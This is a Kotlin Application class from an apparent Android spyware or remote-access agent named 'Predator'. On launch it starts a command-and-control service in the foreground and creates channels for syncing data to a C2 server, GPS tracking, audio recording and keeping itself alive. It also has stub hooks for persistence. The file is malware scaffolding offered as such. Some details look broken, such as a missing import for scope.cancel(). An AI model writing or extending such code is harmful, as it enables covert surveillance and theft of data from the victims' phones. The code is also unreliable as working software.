package com.predator.agent

import android.app.Application
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.os.Build
import android.util.Log
import com.predator.agent.service.C2Service
import com.predator.agent.service.NotificationService
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay

/**
 * Predator Application - Main Application Class
 * Handles initialization, notification channels, and lifecycle management
 */
class PredatorApplication : Application() {

    private lateinit var c2Service: C2Service
    private lateinit var notificationService: NotificationService
    private lateinit var scope: CoroutineScope
    private lateinit var job: Job

    companion object {
        const val CHANNEL_NAME = "Predator_Service"
        const val CHANNEL_DATA = "Predator_Data"
        const val CHANNEL_LOCATION = "Predator_Location"
        const val CHANNEL_AUDIO = "Predator_Audio"
        const val CHANNEL_FOREGROUND = "Predator_Foreground"
        const val NOTIFICATION_ID = 1001
    }

    override fun onCreate() {
        super.onCreate()
        Log.d("PredatorApp", "Application onCreate - Initializing...")

        // Initialize service instances
        c2Service = C2Service(this)
        notificationService = NotificationService(this)

        // Initialize coroutine scope
        job = Job()
        scope = CoroutineScope(Dispatchers.IO + job)

        // Create notification channels (Android 8.0+)
        createNotificationChannels()

        // Start C2 service immediately
        startForegroundService()

        // Initialize persistence
        initPersistence()

        // Register for broadcast receivers
        registerBroadcastReceivers()

        Log.d("PredatorApp", "Application initialized successfully")
    }

    fun getC2Service(): C2Service {
        return c2Service
    }

    fun getNotificationService(): NotificationService {
        return notificationService
    }

    fun getScope(): CoroutineScope {
        return scope
    }

    private fun createNotificationChannels() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            createChannel(CHANNEL_NAME, "Predator Service", "Keep Predator running in background", NotificationManager.IMPORTANCE_LOW)
            createChannel(CHANNEL_DATA, "Data Sync", "Sync data to C2 server", NotificationManager.IMPORTANCE_LOW)
            createChannel(CHANNEL_LOCATION, "Location", "GPS Tracking", NotificationManager.IMPORTANCE_LOW)
            createChannel(CHANNEL_AUDIO, "Audio", "Audio Recording", NotificationManager.IMPORTANCE_LOW)
            createChannel(CHANNEL_FOREGROUND, "Foreground", "Keep Predator alive", NotificationManager.IMPORTANCE_LOW)
        }
    }

    private fun createChannel(channelId: String, name: String, desc: String, importance: Int) {
        val notificationManager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        notificationService.createNotificationChannel(channelId, name, desc, importance)
    }

    private fun startForegroundService() {
        c2Service.startForeground(NOTIFICATION_ID, notificationService.createNotification())
        Log.d("PredatorApp", "Foreground service started")
    }

    private fun initPersistence() {
        Log.d("PredatorApp", "Persistence initialized")
    }

    private fun registerBroadcastReceivers() {
        Log.d("PredatorApp", "Broadcast receivers registered")
    }

    override fun onTerminate() {
        super.onTerminate()
        Log.d("PredatorApp", "Application terminated")
        // Clean up if needed
    }

    override fun onLowMemory() {
        super.onLowMemory()
        Log.d("PredatorApp", "Low memory event received")
    }

    override fun onTrimMemory(level: Int) {
        super.onTrimMemory(level)
        Log.d("PredatorApp", "Trim memory: $level")
    }

    fun destroy() {
        Log.d("PredatorApp", "Destroying application...")
        job.cancel()
        scope.cancel()
        c2Service.stopForeground()
    }
}
